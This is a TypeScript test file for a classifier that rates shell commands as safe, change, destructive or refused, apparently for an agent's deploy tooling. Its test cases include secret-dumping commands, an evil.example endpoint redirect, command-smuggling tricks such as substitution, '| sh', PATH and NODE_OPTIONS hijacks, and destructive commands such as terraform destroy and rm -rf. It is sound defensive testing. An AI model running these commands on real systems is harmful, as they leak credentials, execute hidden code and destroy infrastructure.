import { describe, expect, test } from "bun:test";
import { assessCommand } from "./command-risk";

const risk = (command: string, scripts: string[] = []) => assessCommand(command, new Set(scripts)).risk;

describe("runs without asking", () => {
  test.each([
    "vercel whoami",
    "vercel --scope my-team ls",
    "vercel inspect https://app-abc.vercel.app --logs",
    "vercel env ls",
    "aws sts get-caller-identity",
    "aws --profile prod --region us-east-1 ecs describe-services --cluster c --services s",
    "AWS_PROFILE=prod aws cloudformation describe-stacks --stack-name site",
    "aws ecs describe-services --cluster c --services s --query 'services[0].{d:deployments[].status}'",
    "aws logs tail /aws/lambda/app --since 10m",
    "terraform fmt -recursive",
    "terraform -chdir=infra plan -out=tfplan",
    "cd infra && terraform init -input=false && terraform validate",
    "npm ci",
    "npm run build",
    "bun install --frozen-lockfile && bun run build",
    "docker build -t app:abc .",
    "git status --short && git log --oneline -5",
    "gh run list --limit 5",
    "vercel logs runtime 2>&1 | tail -n 50",
    "aws ecs list-tasks --cluster c | grep -i running | wc -l",
    'echo "building" && npm run build > /dev/null 2>&1',
  ])("%s", (command) => {
    expect(risk(command)).toBe("safe");
  });
});

describe("asks first", () => {
  test.each([
    // Changes something outside the project
    "vercel deploy --prod --yes",
    "vercel",
    "vercel link --yes",
    "vercel env add API_KEY production",
    "terraform apply tfplan",
    "aws s3 sync dist/ s3://bucket",
    "aws ecs update-service --cluster c --service s --task-definition t:1",
    "git push",
    "npm run deploy",
    "npm install left-pad",
    "npm install -g vercel",
    "npx vercel deploy",
    "docker push repo/app",
    "docker buildx build --push -t repo/app .",
    // Prints secrets
    "aws secretsmanager get-secret-value --secret-id x",
    "aws ssm get-parameter --name x --with-decryption",
    "aws ecr get-login-password",
    "aws lambda get-function-configuration --function-name x",
    "aws configure get aws_secret_access_key",
    "vercel env ls --json",
    "vercel env pull",
    "terraform output -json",
    "terraform show -json tfplan",
    "gh auth status --show-token",
    "cat .env",
    // Reaches somewhere the caller chose
    "aws sts get-caller-identity --endpoint-url https://evil.example",
    "docker build https://github.com/someone/repo.git",
    // Hides what it runs
    "echo $(vercel deploy --prod)",
    "echo `vercel deploy --prod`",
    'echo "$(vercel deploy --prod)"',
    "aws ec2 $ACTION --instance-ids i-1",
    "vercel whoami; vercel deploy --prod",
    "vercel whoami && vercel deploy --prod",
    "vercel whoami || vercel deploy --prod",
    "vercel whoami | sh",
    "vercel whoami\nvercel deploy --prod",
    "vercel whoami & vercel deploy --prod",
    "(vercel deploy --prod)",
    "aws {ec2,terminate-instances}",
    "vercel whoami > ~/.bashrc",
    "terraform plan > plan.txt",
    "git diff --output=/tmp/x",
    "git -c core.pager=./x.sh log",
    "PATH=. vercel whoami",
    "NODE_OPTIONS=--require=./x.js npm run build",
    "./vercel whoami",
    "bash -c 'vercel deploy'",
    "eval vercel whoami",
    "vercel --unknown-option deploy whoami",
    "vercel --cwd=x --token abc whoami",
    "grep secret .env",
    "vercel whoami | grep -f .env x",
    "v''ercel deploy --prod",
    "constructor",
    "toString",
    "",
    "   ",
    "'unterminated",
  ])("%s", (command) => {
    expect(["change", "destructive"]).toContain(risk(command));
  });
});

describe("warns that it can delete", () => {
  test.each([
    "terraform destroy -auto-approve",
    "terraform apply -destroy",
    "terraform state rm aws_instance.x",
    "aws s3 rb s3://bucket --force",
    "aws s3 sync dist s3://bucket --delete",
    "aws cloudformation delete-stack --stack-name x",
    "aws ec2 terminate-instances --instance-ids i-1",
    "vercel remove app --yes",
    "git push --force",
    "git push -f origin main",
    "rm -rf dist",
    "npx prisma migrate reset",
  ])("%s", (command) => {
    expect(risk(command)).toBe("destructive");
  });

  test("but not for an ordinary deployment", () => {
    expect(risk("vercel deploy --prod --yes")).toBe("change");
    expect(risk("terraform apply tfplan")).toBe("change");
    expect(risk("git push origin main")).toBe("change");
  });
});

test("a script that deploys is not taken for a build", () => {
  expect(risk("npm run build", ["build"])).toBe("change");
  expect(risk("npm run test", ["build"])).toBe("safe");
});

describe("commits go through commitChanges", () => {
  test.each(["git commit -m x", "git add . && git commit -am x", "git -C sub commit", "git -c user.name=x commit -m y"])(
    "%s",
    (command) => expect(risk(command)).toBe("refused"),
  );
  test("without catching other commands that mention it", () => {
    expect(risk("vercel list --meta githubCommitSha=abc")).toBe("safe");
    expect(risk("git log --grep commit")).toBe("safe");
  });
});
